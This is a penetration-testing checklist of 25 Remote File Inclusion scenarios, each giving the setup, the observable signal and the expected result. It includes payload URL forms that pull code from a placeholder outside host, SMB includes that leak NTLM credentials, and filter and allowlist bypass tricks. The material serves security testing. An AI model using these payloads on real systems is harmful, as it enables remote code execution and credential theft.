# RFI (Remote File Inclusion)

> سيناريوهات مجرّدة: **الموقف · الإشارة · النتيجة المتوقعة**. RFI نادر في
> الـstacks الحديثة، لكن الإشارة قاطعة: المحتوى البعيد اتنفّذ.

1. **Direct `include($_GET['page'])`.** `page=https://host/x.txt` fetched and included. Signal: a marker in the remote file appears in the response. Expected: RCE with a PHP payload.
2. **`allow_url_include=On`.** The wrapper is enabled. Signal: `http://` in the include works. Expected: the same.
3. **`data://` wrapper.** No remote host needed. Signal: the inline payload executes. Expected: RCE.
4. **`php://input`.** The request body is included. Signal: the body is executed. Expected: RCE.
5. **SMB include.** `\\host\share\x.php`. Signal: the server fetches over SMB and leaks NTLM. Expected: credential capture plus execution.
6. **FTP include.** `ftp://host/x.php`. Signal: fetched. Expected: RCE.
7. **HTTPS with a valid certificate.** The include accepts TLS. Signal: fetched. Expected: the same, harder to block by scheme.
8. **Redirect to the payload.** An allowlisted host redirects to the attacker. Signal: the final fetch is remote. Expected: allowlist bypass.
9. **URL with a query.** `page=https://host/x.php?a=1`. Signal: the query is preserved. Expected: parameterised payloads.
10. **URL with a fragment.** Signal: the fragment is stripped but the fetch works. Expected: bypass of a naive URL check.
11. **Encoded scheme.** `h%74tps://host/x`. Signal: decoded before the fetch. Expected: filter bypass.
12. **Uppercase scheme.** `HTTPS://host/x`. Signal: case-insensitive. Expected: bypass.
13. **Double slash.** `https:////host/x`. Signal: normalised. Expected: bypass.
14. **Userinfo in the URL.** `https://trusted@host/x`. Signal: the fetch goes to `host`. Expected: allowlist bypass.
15. **Port variation.** `https://host:8443/x`. Signal: fetched. Expected: egress rules bypassed.
16. **IPv6 literal.** `http://[::1]/x`. Signal: fetched. Expected: local access.
17. **Decimal IP.** `http://2130706433/x` = 127.0.0.1. Signal: fetched. Expected: SSRF-flavoured local access.
18. **DNS rebinding.** A host that resolves to a public IP then to an internal one. Signal: the second fetch hits the internal host. Expected: internal access.
19. **Include a remote JS file.** The app includes `.js` as a template. Signal: the JS is rendered as text or executed server-side. Expected: source disclosure of the payload only — no impact.
20. **Include a remote image as PHP.** The remote server serves a PNG with PHP appended. Signal: the include executes the PHP part. Expected: RCE.
21. **Include with a wrapper chain.** `php://filter/resource=https://host/x`. Signal: the remote file is filtered and executed. Expected: RCE.
22. **Include in a template engine.** `{{ include('https://host/x') }}`. Signal: the remote template is rendered. Expected: SSTI/RCE.
23. **Include in an XSLT processor.** `document('https://host/x')`. Signal: the remote document is read. Expected: data exfiltration or XXE-like read.
24. **Include in a PDF/HTML renderer.** A remote stylesheet or image. Signal: the renderer fetches it. Expected: SSRF and blind exfiltration.
25. **Negative control.** Includes are resolved from a fixed local map; no URL is accepted. Signal: a remote URL returns an error with no fetch. Expected: no finding.
